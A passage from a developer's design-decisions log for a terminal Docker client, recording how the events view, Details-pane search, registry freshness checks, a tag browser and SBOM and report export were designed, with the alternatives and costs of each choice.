the brief left a choice open, it was decided here without stopping to ask. No OpenSpec change
was opened: the brief asked for the capability specs themselves to be edited
(`engine-events`, `object-selection`).

### E1 — The hold is a copy, not a position in the ring

**Decided:** holding copies all of `Events` (at most 1000 entries) into the model and draws
only that copy; `‖ held +N` counts the ring's appends since (its end minus the end at the copy,
so evicted entries count). The old position-based scroll-back (`evFollow`/`evEnd`) is gone: an
absolute index cannot keep rows still once the ring turns over. **Cost:** up to one extra
history's worth of memory while held. Nothing in `internal/live` changed; the hub does not know
the view is held.

### E2 — Keys at the edges

**Decided:** `PgDn`/`Ctrl+F` stop at the newest held entry and do not resume (only `↓` past it,
`G`, `End`, `Space`, `f` do), so paging down cannot drop a hold by accident. `↓`, `PgDn`, `G`
while live do nothing. `Space` on an empty history holds nothing and says "No events to hold
yet." `Esc` leaves the pane and keeps the hold; so does a jump, so `4` returns to the same row.
`Ctrl+B` counts as a read-back key with `PgUp`.

### E3 — Every row has the gutter, live or held

**Decided:** the two-cell gutter is drawn while following too, so columns do not shift when the
view is held. Events are therefore two cells narrower than before.

### E4 — Which row an event means

**Decided:** images try, in order, the reference in `name`, the actor ID as a reference (a pull's
actor is the reference it pulled; the fake and the daemon put only the repository in `name`),
then the image ID's first row (list order). References are compared exactly, unnormalised.
An event type outside container/image/volume/network, or with no actor ID, has no object.

### E5 — Absent rows always wait; who cancels the wait

**Decided:** a row not found always waits (`Options.JumpWait`, 2 s; tests use 300 ms), even for
a `destroy`: deciding "gone" from the action would be wrong for an ID reused by a re-create of a
volume or network name. The wait marks the list dirty and clears its debounce, so the next
frame asks. It is retried after every update (`afterChange`), expired on the frame tick, and
cancelled by leaving the kind — and, beyond the brief, by any key in the List pane, so a late
row never moves a highlight the operator has already moved. On success the status says
"Found …" unless a filter was cleared (that notice wins). As in the Space view, a filter is
cleared even when the row then turns out to be absent.

### E6 — Space in the Details pane only

**Decided:** `Space` no longer pages in Events; `object-selection` now says Details only and
points to `engine-events` for the Events pane. `TestEventsPane` expects `‖ held +0` where it
expected `‖ +`.

## Round ten — search in the Details pane

`/` in the Details pane: find in Info, Inspect, Processes and Changes; filter in Logs; the
Inspect key path named in the bar. The brief asked for decisions to be made and recorded rather
than asked about; every place it left a choice open has an entry. The change is
`openspec/changes/archive/2026-11-05-details-search/`.

### Q1 — Find where the text is a document, filter where it is a stream

**Decided:** one key, two behaviours. Info, Inspect, Processes and Changes *find*: no line is
hidden, matches are marked, `Enter`, `n` and `N` move between them. Logs *filters*: lines that do
not match are hidden, and following and scrolling back work inside what is left. The bar says
which it is doing (`find:` or `filter:`).

**Alternative:** the same behaviour everywhere — filter everything, or find everywhere.

**Why:** a line of an inspect document means something only under its parents —
`"Status": "healthy"` alone does not say whose status; hiding the lines around it removes the
answer to "where is this?". A log line is a record that stands alone, and the question asked of
5000 of them is "show me the ones that say error" — what `grep` answers. Finding in a stream that
keeps moving would also make `n` chase a target that scrolls away under it. **Cost:** two
behaviours behind one key; `n`/`N` do nothing in Logs.

### Q2 — One bar, in the last content row; no row while closed

**Decided:** the bar is drawn in the pane's last content row only while it is typed in or a query
is kept; the tab then lays out in one row fewer. In Logs it lives in the status row, before the
state (`filter: error  ● following · 12 of 5000 match`). `/` opens it on every tab: on Stats and
Findings, which are not text, it says `nothing to search on Stats` rather than doing nothing.

**Alternative:** a bar in the pane's border; or `/` ignored on Stats and Findings.

**Why:** the border holds the title and tabs and is already cut at 80 columns. A key that does
nothing on two tabs is a mode to remember; a bar that says why is not. **Cost:** at 80×24 the
pane shows six rows of text instead of seven while a search is open.

### Q3 — Matching: case-insensitive substring of the stripped text, literally

**Decided:** escape sequences are removed before matching, whether colour is drawn or not, so
`ERR\x1b[0mOR` matches `error` and `31m` matches nothing. Case is folded rune by rune
(`unicode.SimpleFold`), so a match's offsets are always offsets of the text itself, even where
a rune's other case has a different length. The query is taken as typed — no pattern syntax,
and spaces are kept (unlike the List filter, which trims), so ` error` can be told from
`terror`.

**Alternative:** regular expressions; matching the raw line; `strings.ToLower` on both sides.

**Why:** a pattern is a second language to get wrong in a one-row bar, and the brief excluded it.
The raw line matches the daemon's colour codes. Lowering both sides breaks the mapping from a
match back to the bytes to mark (`İ` lowers to two runes). The stripping is the desk's own walk
(`search.Strip`), the same one that marks, so the two cannot disagree on an offset.

### Q4 — A jump is a pending seek, settled in `render` after layout

**Decided:** keys never write `textView.off`. `Enter` sets a pending seek; `n` and `N` add to a
pending step (two presses before a frame count twice). `render` runs `layout(w)` first, then
chooses the current match, applies the step, and only then moves the offset — to the wrapped row
that holds the match's first byte, found from a row → (line, offset) map that `layout` builds. A
match already on screen does not move the view; one off screen is placed a third of the way
down, so the lines above it — its parents, in Inspect — are visible. While typing, the view does
not move; the current match is the first at or below the top row, so `1 of 9` means "the next
one from here", and Enter goes to it. `n` and `N` step from the current match, not from wherever
the view was scrolled since.

**Alternative:** move the view as each character is typed (incremental search); compute the row
in the key handler.

**Why:** the width, and so which row a match is on, is known only inside `render`; a handler that
guessed would be wrong after a resize or a wrap toggle. Moving while typing makes the text jump
under every keystroke, and the brief asked for the jump on Enter.

### Q5 — Memoised by (content version, query); the filter grows by what arrived

**Decided:** `textView` gains a version, bumped only when `set` is given lines that differ.
`set` now ignores identical lines — Info, Processes and Changes call it on every frame — which also
stops them being re-wrapped every frame. Matches are kept per view for (version, query); Inspect
key paths for the inspect version. The Logs filter keeps the absolute indices of matching lines
for (ring, query, scanned-to): each frame tests only the lines that arrived since, drops indices
the ring has discarded, and copies out of the ring only the matching lines it is about to draw.
A new query, or a new ring (another container), tests the held lines once.

**Cost:** the indices take at most 40 kB. Under a flood the work per frame is the lines that
arrived, at most the ring's 5000 — D8's "a frame does not depend on how much arrived" holds for
an open filter only up to that bound. Testing 5000 lines of 200 bytes takes about 3.6 ms
(`BenchmarkFind5000Lines`), once per keystroke.

### Q6 — The mark: bold and underlined; reversed for the current one; brackets with no colour

**Decided:** a match is bold and underlined, in the accent colour where the theme has one; the
current match is reversed too. The marks are written per wrapped row, so a match broken by the
wrap is marked on both rows, and the line's own colour is restored after each mark (a colour
change inside a match re-asserts the mark). With no colour at all — `NO_COLOR`, or a terminal
without it — the renderer draws no attribute (T5), so matches are bracketed: `›…‹`, the current
one `»…«`.

**Why:** bold and underline survive a theme without colours (`mono`); the accent is checked for
contrast against every theme's background (`TestThemesAreLegible` now checks the match colour
too) and, reversed, becomes a background of the same contrast. **Cost:** brackets lengthen a row
by two cells per match; a row they push past the pane is cut at its end, as any long row is.

### Q7 — The Logs filter says what it searched, and only that

**Decided:** the count is against the lines held: `● following · 12 of 5000 match`, and when
nothing matches, `no match in the 5000 lines held` — never a bare "no match". The existing
`N older lines scrolled out` is kept beside it. Nothing is fetched to search further back.

**Alternative:** reopen the stream with a larger tail, or ask the daemon for the whole log.

**Why:** a filter that said "no match" while the daemon held the line would be believed. Reading
further back is a request the brief excludes, and would still not be exhaustive (the daemon's
own log rotation). The README and the help say that older output is not searched.

### Q8 — Following and scrolling back inside the filtered set

**Decided:** the position is still an absolute ring index (`logEnd`), so the rest of the Logs
code is unchanged; with a filter, scrolling moves by matching lines, the bottom of a held view is
always a matching line, and going past the newest match follows again. The status row counts
`newer matches`. Changing the query while scrolled back keeps the place; if no match is left
above it, the oldest match is shown — as when lines scroll out of the ring.

### Q9 — `n` and `N`: shadowing "new" only while a search is open

**Decided:** while the current tab has a query, `n` is the next match and `N` the previous; the
hints then drop `n new`. When the query is cleared (`Esc`), `n` is "new volume" / "new network"
again. While the bar is typed in, `n` is a letter.

**Alternative:** other keys for next/previous (`Ctrl+N`, `↓`, `Enter` again).

**Why:** `n`/`N` are what `less`, `vim` and `man` use; `N` meant nothing in the desk. The action
shadowed opens a form and sends nothing, so a slip — the search was cleared and `n` opens "new
volume" — costs one `Esc`. B7 said the Details pane's own keys do not collide with actions; this
is the one exception, and it exists only while a search is open.

### Q10 — While the bar is typed in, every key is text

**Decided:** the bar is routed in `onKey` directly after the List filter — before `q`, `?`, `S`,
`T`, `r`, the digits, `[` `]`, `Tab`, the pane and every action. Only `Ctrl+C` (and a terminal
too small to draw) go first, as for every input. A pending confirmation being prepared is dropped
by the first key, as B26 already does.

### Q11 — Queries are per tab, cleared with the object; the bar stays open

**Decided:** each tab keeps its own query (in its view, or in the search state for Logs, Stats
and Findings). A new highlighted object clears all of them. If the bar is being typed in at that
moment — a refresh can move the highlight — it stays open and empty, so the next key typed is
still text and cannot land on an action of the new object.

**Esc** clears the query and closes the bar, whether typing or not; with no query, `Esc` returns
to the List. **Cost:** this differs from the List filter, whose Esc restores the previous filter;
the brief asked for clearing.

### Q12 — The key path: indentation and the last key at each depth

**Decided:** `internal/keypath` derives the path of every line of `json.Indent` output from its
indentation alone: its parent is the last line opened one level up; its segment is its leading
`"key":`, or `[n]` in an array. A key that is not a plain name (`com.docker.compose.project`,
`80/tcp`) is written `Labels["com.docker.compose.project"]`, so the dots stay unambiguous; a
closing line has the path of what it closes. It is shown on Inspect only, and derived once per
document. **Found:** the daemon reports a container's health under `State`, so the bar reads
`at State.Health.Status`; `Config.Healthcheck` holds the test. Tests use the real place.

### Q13 — The fake's log lines vary

**Decided:** a container without a fixed `LogLine` now writes a slow request every 13th line and
a failed one (`level=error … status=500`) every 31st, so `make sandbox` has something to filter.
`docs/screens/17-under-flood.txt` was captured before and still shows uniform lines; it was not
recaptured.

### Q14 — Left out

Search in Stats and Findings (not text — Findings has its own `/` in the Packages view); patterns;
reading older log output; remembering a query across objects; search in the Events and Jobs
panes. None was asked for, and each would need its own answer to "what was searched".

## Round eleven — image freshness: what the tag names upstream

Images › Upstream, the list's `UPSTREAM` column, `U` and `--no-registry`. The change is
`openspec/changes/archive/2026-11-09-image-freshness/`; its design numbers these decisions F1–F12. Here they are
**U1–U12**, because F1–F12 already name round four's (image findings) and the code cites both.
U13 onwards were decided while implementing, where the brief said to decide and record rather
than stop and ask.

### U1 — The desk becomes a registry client; the verdict is its own capability

**Decided:** `internal/registry` (the wire: references, credentials, challenges, the walk),
`internal/freshness` (the comparison, the caches, the fallback decision, the batch) and
`internal/ui/upstream.go`. Nothing in `image-operations` or `resource-browsing` changes.
**Alternative:** a delta on `image-operations`, which never had a registry.

### U2 — Four requests, and the third only when it can differ

**Decided:** anonymous manifest request with all four media types (OCI index, Docker manifest
list, OCI manifest, Docker schema 2); the token realm only on a Bearer challenge; the platform
manifest only when the tag's digest is not the local one; the config only when its digest is
not already known. A current image costs one request; a moved one three (plus a token).
**Alternative:** always fetch the config — requests that cannot change the verdict.

### U3 — The local digest is `RepoDigests`, never the image ID

**Decided:** the image's `RepoDigests` entry for the reference's repository, normalised. The
image ID is used only as a hint for skipping the config request (on a classic store it is the
config digest) and never as the thing compared. An image with no entry is *not applicable*.
**Alternative:** the ID — right on a containerd store, silently wrong on a classic one.

### U4 — The reference is normalised before anything is asked

**Decided:** `distribution/reference`. Docker Hub is asked at `registry-1.docker.io`, with the
path `library/alpine`; a digest-only reference is *not applicable*, not an error; a reference
with a tag and a digest follows its tag.

### U5 — Credentials: the CLI's key, then helpers, then `auths`

**Decided:** `credHelpers[key]`, then `credsStore`, then `auths[key]`, then anonymous; the key
is the CLI's (`https://index.docker.io/v1/` for Docker Hub). `auths` keys are compared by host
name, ignoring a scheme and a path, as the CLI does. `credsStore` answering "credentials not
found" falls through to `auths`. The configuration directory is `dockerctx.ConfigDir`, the same
rule the context resolution uses; it is re-read on every check. A helper's name must match
`[A-Za-z0-9][A-Za-z0-9._-]*`; it runs with a context, a five-second bound and `WaitDelay`, its
output capped at 64 KiB and never quoted — a failure says how it failed, not what it printed.
Checked against the real `docker login` (TESTING.md, round eleven).

### U6 — A secret that prints as a mask, in its own package

**Decided:** `internal/secret`; `forensics.Secret` is an alias. Passwords, identity and registry
tokens, bearer tokens and helper answers are all `secret.Secret`. The token cache is keyed by a
hash of the credential, never by its text.

### U7 — Anonymous first, then the challenge; tokens cached per scope

**Decided:** the token cache is keyed by registry host, realm, service, scope and credential;
in memory only. A `401` with a cached token drops it and fetches one fresh, once; a second
`401` is final. The credential sent to a realm — on whatever host — is the one configured for the
registry host. Basic is answered only with a configured password.

### U8 — The fallback is sequential, bounded, and only for an absent answer

**Decided:** the desk's attempt is bounded at ten seconds; then `DistributionInspect` with the
credential as `authconfig.Encode` writes it. `registry.Fallback` decides from the error's kind
alone: name, connection, TLS, timeout, quota, unreadable, helper → ask the daemon; not found,
`401`, `403`, a refused token, a local refusal → the answer stands. The daemon's `page not found`
is `KindUnsupported` (*the daemon cannot ask*), distinct from a missing manifest (*gone*).

### U9 — Every state names its cause, and none says stale

**Decided:** current, moved, gone, unknown, not applicable. A direction is given only when both
build times parse, are after the epoch, and differ; the sentences say the times are the
producers' claims. `newer` and `stale` appear nowhere (a test searches for them).

### U10 — Caches keyed by what cannot change meaning

**Decided:** descriptors by host/path:tag, configs by digest, local facts by image ID, fallback
answers by daemon and name:tag, and the verdict the column shows by image ID and reference. Each
holds the time it was obtained; the tab shows that age. No TTL, no polling.

### U11 — The surfaces: one tab, one column, one batch key

**Decided:** the tab after Findings; `UPSTREAM` at priority 9, the highest, so it is the first
column dropped (at 80 columns, and at 120 in the default layout, where the list pane is narrow);
the cell is one word, `+4d` only when both times were obtained.

### U12 — Egress is a switch, and trust is not widened

**Decided:** `--no-registry` refuses every registry request before a connection, and the
daemon fallback too (U16). TLS uses the system roots; plain HTTP to loopback hosts only; a
redirect may not go to plain HTTP elsewhere or downgrade from HTTPS; `Authorization` is dropped
when a redirect changes host. Bodies: manifests 4 MiB, configs 32 MiB, token answers 1 MiB. The
config's digest is checked before it is read. Registry and daemon text goes through
`freshness.Sanitize`.

### U13 — An identity token is exchanged on GET, as a Basic password

**Decided:** an `identitytoken` is sent to the token realm as the Basic password of a GET.
**Alternative:** the OAuth refresh-token form, which is a POST. **Why:** the check promises GET
and HEAD only (U12); registries that issue identity tokens (ACR, Harbor) accept them this way.
**Cost:** a registry that accepts only the POST form answers *refused*, and the daemon is not
asked, since a refusal is an answer.

### U14 — A platform no longer published is *unknown*, not *moved*

**Decided:** when the tag's index no longer lists the local platform, the verdict is unknown with
that sentence, and nothing is compared. **Why:** *moved* would invite pulling, which would fail
or bring another platform.

### U15 — A batch does not retry a quota refusal through the daemon

**Decided:** a single check falls back on `429`; `U` stops on it instead. **Why:** the quota is
usually per address, and the daemon is usually at the same address: asking it would spend the
last of the quota on the batch, not on the operator's next pull.

### U16 — `--no-registry` forbids the fallback too

**Decided:** under the switch the daemon is not asked either. **Why:** the switch is the air-gap
switch; the daemon's distribution request is registry egress made on the desk's behalf.

### U17 — `r` asks again only while the tab is on screen; `U` is a key, not an action

**Decided:** `r` keeps refreshing every list, and when Images › Upstream is shown it also asks
again — as `r` re-takes the Processes snapshot. `U` is handled beside `S` and `T` rather than in
the kind's actions, which are the guarded mutations (each needs a confirmation, and read-only
mode refuses them); `U` only reads and must work in read-only mode.

### U18 — The sandbox's registry is under `.invalid`

**Decided:** `fake-dockerd` seeds `registry.sandbox.invalid/acme/web:2.3` (moved),
`…/acme/cron:1` (current) and `…/acme/legacy:0.9` (gone), answered by its
`/distribution/{name}/json`. The registry client treats a name under `.invalid` as not resolving
without a lookup (RFC 6761), so the sandbox shows the fallback with no network at all — not even
a DNS query. `SeedUpstream` is separate from `SeedDemo`, whose figures the Space tests pin.
**Cost:** `U` in the sandbox would still ask Docker Hub about the demo's other images; the
sandbox does not pass `--no-registry`, so that the tab is seen working.

### U19 — The fake engine answers `POST /auth`

**Decided:** so that the real `docker login` can write a configuration the desk is tested
against. It checks and keeps nothing.

### U20 — The column appears once something has been checked

**Decided:** until a check has answered in the session, the Images list has exactly the
columns it had before this round. **Alternative:** always show `UPSTREAM`, blank. **Why:** where
it fits, a blank column still takes its share of the spare width, and truncated a tag
(`lts-alp…`) that the CLI shows in full — a cost paid by every operator who never asks. Once the
operator has asked, it is shown, and it is still the first column dropped when the list is
narrow.

### U21 — Left out

A private-CA flag, ECR and GCR signing, mirrors on the desk side, ordering versions, listing tags,
background polling (all non-goals of the design).

## Round twelve — the repository browser: a registry's tags, and one build by its digest

`B`, `registry.ListTags` and `registry.Describe`, `internal/repository`, `plan.PullPinned`, `P` on
Upstream's moved verdict, and `fake-dockerd -registry`. The change is
`openspec/changes/archive/2026-11-09-repository-browser/`; its design numbers these decisions L1–L16, and so does
this round. Where the brief left a question, it was decided here and the work went on.

### L1 — Its own capability and its own package

**Decided:** a new capability `repository-browser`; `internal/repository` (the listing, the
join, the session cache, the build-time batch); the wire in `internal/registry`; the view in
`internal/ui/repository.go`, a full-screen view after `space.go`. The pinned pull is a delta on
`image-operations`, which owns pulling. **Alternative:** put it in `internal/freshness` — whose
subject is one local image, not a repository.

### L2 — Paging follows `Link`, on the same host and path only

**Decided:** `GET /v2/<path>/tags/list?n=100`; the next page is exactly the one the registry's
`Link: <…>; rel="next"` names, resolved against the request, and followed only if it is the same
scheme, host and `tags/list` path — a registry cannot send the desk, with its credential, to
another host by way of a page. A refused link is said in the header. A registry that names no
next page has none: the desk does not guess `last=` itself. Names outside the tag grammar
(`[A-Za-z0-9_][A-Za-z0-9_.-]{0,127}`) are dropped and counted, never drawn: they came from the
registry. The cursor is the link's path and query; a cursor for another repository is refused
before a request. **Alternative:** build `?last=` from the last tag when `Link` is absent — it
would invent pages the registry did not offer.

### L3 — 1000 held

**Decided:** at most 1000 tags (ten pages); a page that would pass the cap is cut and the
listing is marked capped, after which `Tab` says the registry has more. The registry returns
pages in its own (lexical) order, so the 1000 held are the first 1000 in that order, not the
newest; the header says pages come in the registry's order.

### L4 — Natural text order, never recency

**Decided:** digit runs compare by value, everything else byte by byte, equal values fall back
to bytes (`3.28.03` before `3.28.3`, `v01` before `v1`): a total order. The header reads *Tags are
in text order, numbers by value (3.9 before 3.10): never by recency, which a tag list does not
carry.* **Alternative:** semver — most tags are not semver, and a semver order looks like a
release order, which it is not.

### L5 — Describe is one GET, when the highlight rests; not a job

**Decided:** `registry.Describe` sends the tag's manifest request (all four media types) and
stops: digest, media type, an index's platforms (attestations and `unknown/unknown` left out).
It runs once the highlight has rested for the desk's select delay — holding `↓` describes only
where it stops — and a description still in flight for a row the highlight has left is
cancelled. Answers are kept for the session by host/path:tag with their time; a kept row is not
asked again until `r`. Listing and describing are single requests bounded at ten seconds and
shown in the view's title, not jobs: a job per highlighted row would fill the Jobs pane with
reads. `d`, which can send dozens, is a job.

### L6 — A 401 never claims absence

**Decided:** on the tag list and on a manifest, a 401 that stays a 401 after the challenge is
answered reads *the registry answered 401 - it does not have this repository, or this credential
is not allowed to see it* — with *(the request was anonymous: no credential is configured for
this host)* when it was. Docker Hub and GHCR answer 401 for both cases; the desk cannot tell
them apart and does not pretend to. A 404 says the registry has no such repository, because that
is what a 404 says. The sentence is the brief's, ASCII hyphen included. Upstream's own wording
for its checks is unchanged.

### L7 — The join is by digest, with a precedence

**Decided:** the remote digest is compared with the `RepoDigests` of local images of the same
repository (`Ref.SameRepository`), never with an image ID (U3). Tags are read from `RepoTags`,
where a digest-only entry (the containerd store lists `name@sha256:…` there) is not a tag. In
order:

| HERE | when |
| --- | --- |
| `here` | an image records the digest under this tag, or under no tag of the repository |
| `here, the tag moved upstream` | an image carries this tag and records another digest |
| `same build as <tag>` | an image records the digest under another tag (the first, naturally) |
| `-` | none of these |

An image built here, which records no digest, joins nothing — even when it carries the tag:
there is nothing to compare. **Why this order:** `here` answers "do I need to pull?"; a moved
tag is about the tag the row names; the same build under another name is the last thing worth
saying.

### L8 — The daemon's platform is mapped, not guessed

**Decided:** `engine.Info.Architecture` is the kernel's machine name (`x86_64`, `aarch64`,
`armv7l`); it is mapped to an index's (`amd64`, `arm64`, `arm/v7`), and the OS from `OSType`.
An index with no build for it says `no amd64 · …` on the row and a sentence below it, and
`PullPinned` carries a blocker: the daemon would refuse with *no matching manifest*. A single
manifest, or a daemon whose architecture is not known, is never said to lack a build — nothing
read could say so.

### L9 — `d` is the rows on screen, as one job shaped like `freshness.Batch`

**Decided:** the rows drawn at that moment, skipping those already timed; one credential
resolution; then `Resolve` per row with the daemon's platform — up to three requests (the tag's
manifest, the platform's, its config; a config read before is cached by digest). A quota
refusal stops the job and says when it resets; what was read is kept. Another failure is that
row's answer and the job goes on. Cancellation stops it before the next request. A time names
the platform whose config it came from (`2026-10-20 amd64`), because an index's builds can
differ. The job also refreshes each row's description. **Alternative:** every row held — up to
3000 requests, against a quota shared with `docker pull`.

### L10 — One pinned pull

**Decided:** `plan.PullPinned(snap, Pinned{Name, Tag, Digest, NoBuildFor})`: `TierTyped`, `Word`
= the tag, one `OpPullImage` step whose ID is exactly `name:tag@sha256:<digest>`. The dialog's
target line is `name:tag (sha256:short)`; the first effect is *Pulls exactly <the full
reference>*, wrapped and never cut; the second says the daemon fetches the digest, not the tag,
so a tag that moved since it was read changes nothing. The browser's `Enter` and Images ›
Upstream's `P` on a moved verdict both build the same action (`pinnedPullAction`) and go through
`invokeOn`, so read-only mode refuses them where it refuses every pull. `P` anywhere else is the
pull form, as before. The typed-word input is sized to the word (a tag may be 128 characters).

### L11 — The premise that the pull tags the image did not hold

**Found:** the brief said `name:tag@sha256:…` "already tags the pulled image". It does not, with
this client: `client.ImagePull` (moby client v0.6.2, `getAPITagFromNamedRef`) sends
`fromImage=<name>` and `tag=<digest>` when a reference carries both — the tag never reaches the
daemon, which records the image as `name@sha256:…` (the containerd store lists that among the
image's tags; the classic store as a `<none>` row with a digest). **Decided:** pull exactly what
was specified, and say in the dialog what the daemon records and that a local `name:tag` is
neither created nor moved. The join still says `here` after the pull, because it is by digest.
**Alternative, not taken:** a second request tagging the image — a second mutation the dialog
would have to confirm, and one that moves a local tag the operator may rely on.

### L12 — Keys

**Decided:** `B` beside `S` and `U` — a read, not one of the kind's guarded actions, so it works
read-only; the pull inside it goes through them. In the view: `e` the name line, `/` the filter,
`Tab` next page, `d` build times, `c` cancel them, `r` forget this repository's answers and ask
again, `Enter` the pinned pull. While the name line or the filter is typed in every key is text.
`Esc` steps out of a line (the name line puts back what was there, asking nothing), then clears
a filter, then closes; `B` closes too. Closing drops a list or a description in flight; a `d`
job keeps running in Jobs, where `c` cancels it.

### L13 — `--no-registry` refuses to open; read-only browses

**Decided:** under `--no-registry` `B` does not open the view and the status line says why — the
browser has nothing to show without asking a registry. Read-only mode does not stop it: every
request is a GET.

### L14 — One registry client for Upstream and the browser

**Decided:** one `registry.Client`, so one token cache, one config cache and one
`--no-registry`.

### L15 — The sandbox serves a real loopback registry

**Decided:** `fakeregistry.Listen(addr)` refuses anything but a loopback address;
`fake-dockerd -registry 127.0.0.1:0` serves `acme/api` there — releases for amd64 and arm64/v8,
`3.28`/`3`/`latest` naming `3.28.3`, an arm64-only `3.29.0-rc.1`, and 92 nightlies so the list
has a second page — and seeds three local images: `3.28.2` (`here`), `3.28` pulled before it
moved (`here, the tag moved upstream`) and `stable` (`same build as stable` on `3.27.0`).
`make sandbox` passes `-registry 127.0.0.1:0`. The fake daemon's pull by digest now records the
image as the containerd store does — its ID is the digest pulled — so `RepoDigests` names it;
before, it invented an ID and the join could never have said `here` after a pull.
`fakeregistry` gained `tags/list` (lexical, `n`, `last`, `Link`), `AliasTags`, `Conceal` (401
whatever the credential, as Hub answers) and `SetLinkBase` (a `Link` to another host).

### L16 — Left out

Search, `_catalog`, `hub.docker.com`, ordering or filtering by date, deleting or pushing tags,
tagging the pulled image locally (L11), several repositories at once, polling.

## Round thirteen — evidence export: what was computed, written to one file

The request: write the analysis the desk already computes — an image's findings and packages,
the Space account — to files, deterministically, with no new dependency. Fixed by the request:
four formats (the desk's own JSON, SPDX 2.3 JSON and CycloneDX 1.5 JSON for packages only, and
text); `w` in Findings, Packages and Space with a format, a path and a confirmation, prefilled
`~/docker-desk-<kind>-<object>-<YYYYMMDD>.<ext>`; a headless `--report`; standard library only;
sort by name then version and never by map order; identical input, identical bytes; no absolute
host path, timestamp, user name or unneeded ID; mode 0600; an existing file refused unless
`--force`, a directory refused, no partial file on error; pure serializers in `internal/report`
taking plain structs, nothing serialized in a view; works read-only; a failed export never blocks
the desk and is said in one sentence. Where it left a choice open, the choice is recorded here.

### X1 — Two packages: `report` serializes, `report/collect` decides what goes in

**Decided:** `internal/report` holds plain structs (`Image`, `Space` and what they contain), the
four serializers, `Render`, and the one function that writes a file. It imports only the standard
library — nothing of the desk's — so no serializer can reach the daemon, the network, or a
`Secret`. `internal/report/collect` converts a `forensics.Report` with its live findings, or the
Space view's account and `space.Index`, into those structs, and also holds the command line's
fetch (`FetchImage`, `FetchSpace`). The views call `collect` and `report.Render`; they build no
JSON and format no lines.

**Alternative:** serializers that take `forensics.Report` directly. Shorter, but then "plain
structs" would be the analysis's own types, a `Secret` would be one field away from every
encoder, and a change in the analysis would silently change the files.

**Cost:** a second description of a finding and a package (the report structs), kept in step by
hand; the golden files catch a drift.

### X2 — One image document, whichever view it is exported from

**Decided:** `w` in Findings and `w` in Packages export the same document — the image, its config,
layers, attestations, notes, findings (from the archive and the live join) and its packages — in
any of the four formats. Only the prefilled name (`findings` / `packages`) and the format first
offered (`json` / `spdx`) differ. Space has its own document, in `json` or `text`; SPDX and
CycloneDX are refused for it, because they describe packages.

**Why:** "json: everything computed, one document per export". Two image documents that each
held half would make "everything" depend on where the key was pressed.

### X3 — The TUI and `--report` produce the same bytes

**Decided:** both analyse with `collect.AnalysisOptions` (the tab now calls it too), inspect the
containers `collect.FactsTargets` names (the tab's old loop, moved), join with
`forensics.LiveFindings`, and convert with `collect.Image`; Space goes through `collect.Space`
from the same `space.Build` input. `ui.TestExportFindingsIsTheCommandLinesDocument`,
`ui.TestExportPackagesAndSpace` and `e2e.TestExportFromTheSandbox` compare the two entry points
byte for byte.

**Cost:** the live half is the daemon's state at the moment of the export. An export of an image
whose containers change between two exports differs in its live findings — which is the
evidence changing, not the output being unstable.

### X4 — Determinism: the serializer orders everything itself

**Decided:** each serializer copies its input and sorts every list by a total key — packages by
name, then version (installed, else declared), then ecosystem, architecture, both versions, purl,
state and reason; findings by the Findings tab's group order (config, layer, filesystem, secrets,
binaries, supply, live; an unknown group after them), then layer, rule, path, subject, evidence
and every other field; layers by index; notes, environment names and references alphabetically;
databases deb, apk, rpm; Space's groups largest first, then by their images. The package counts
are recomputed from the rows. JSON is written with `encoding/json` from structs only (no map is
encoded), indented, HTML characters unescaped, with a final newline. A finding's `Detail` keeps
its order: it is evidence order, read from the bytes.

**Why:** the caller's order — a map's, a view's chosen sort — must not reach a file.
`TestEveryFormatIgnoresInputOrder` shuffles the input twenty ways per format;
`collect.TestTwoExportsAreIdentical` runs the analysis twice.

### X5 — What a file may carry

**Decided:** in: image IDs, layer digests and diff IDs, the reference the operator named,
platform, paths *inside the image*, container *names* (a live finding is about one), volume names,
masked evidence, the tool's version. Out: the daemon's address, name and version; container IDs;
every time (image creation, analysis, account, build-cache last use); the analysis's archive
paths; environment variable values (names only, as B23); a secret's value — a finding has
`value_masked: true` instead. `collect.TestNothingAFileMustNotHold` checks every document of the
sandbox for the demo's secret values, environment values, container IDs, the daemon's socket and
name, and today's date.

**Cost:** a Space export does not say which daemon it is of, nor when. The file name (with the
date and the context) and the operator's own records say that; the document says what was
measured.

### X6 — SPDX 2.3: the schema's required fields, and nothing guessed into them

**Decided:** one package per joined row, `SPDXRef-Package-<n>` in the document order, each
`DESCRIBES`d by the document. `downloadLocation`, `licenseConcluded`, `licenseDeclared` and
`copyrightText` are `NOASSERTION`; `filesAnalyzed` false. `versionInfo` is the installed version,
else the declared one, and absent when neither side states one. The state, the reason, both
versions, the licence as each source wrote it, the layer and the database are in the package's
`comment`. `creationInfo.created` — required — is fixed at `1970-01-01T00:00:00Z`, and
`creationInfo.comment` says why. `documentNamespace` is
`https://docker-desk.invalid/spdx/<image>/<platform>/<content digest>`: unique per content, never
resolved (`.invalid`, as U18).

**Alternatives:** the time of writing (breaks byte identity, and is a timestamp the request rules
out); the image's creation time (not computed by the analysis, and SPDX means the document's
time); the licence text in `licenseDeclared` (dpkg's and apk's licence fields are free text, and a
string that is not a valid SPDX expression makes the document invalid; rewriting it into
`LicenseRef-…` with extracted texts would be the desk inventing structure).

### X7 — CycloneDX 1.5: properties for what the format has no field for

**Decided:** `metadata.component` is the image (`type: container`, the reference as name, the image
ID as version, the platform as a property); `metadata.tools.components` names docker-desk. Each row
is a `library` component, `bom-ref: pkg-<n>`, with `version` and `purl` under the same rules as
SPDX, the licence as `licenses[].license.name` (free text is valid there), and the row's facts as
`docker-desk:*` properties (`state`, `why`, `declared-version`, `declared-purl`, `installed-version`,
`layer`, `database`…), in a fixed order. `serialNumber` is a version-5 (name-based) UUID of the
content, which matches the schema's pattern; `metadata.timestamp`, optional, is left out.

### X8 — Nothing is filled in

**Decided:** a row's state is the view's own word from the same join (K6, K7): an npm, pip or Go
package, one without a purl, one whose database cannot be read, is `not checkable` with its reason
in every format. No version is derived; no purl is built for an installed package (its namespace —
the distribution — is not known); the SBOM's purl is written as the package's purl only when the
version beside it is the one it names — for a `version differs` row it is kept as
`declared-purl` instead.

### X9 — Consent: a path shown in full, then `y`

**Decided:** the dialog's first step offers the formats the document has (`Tab`, `↑` `↓`) and the
path; changing the format swaps a known extension (`.json`, `.spdx.json`, `.cdx.json`, `.txt`) and
leaves any other name alone. `Enter` expands the path, refuses there and then what would be
refused (an existing file, a folder, `~user`), renders the bytes, and asks: the absolute path, the
format, the size, the mode. Only `y` writes, and the question arms afresh (B25): a `y` typed as it
appears is ignored. `n`, `Esc` or Backspace go back to the path with it as typed. The TUI never
replaces a file — there is no `--force` inside the desk; `--force` exists for `--report` only, and
is refused without it.

**Alternatives:** an overwrite prompt in the TUI ("replace? y") — a second consent for the one case
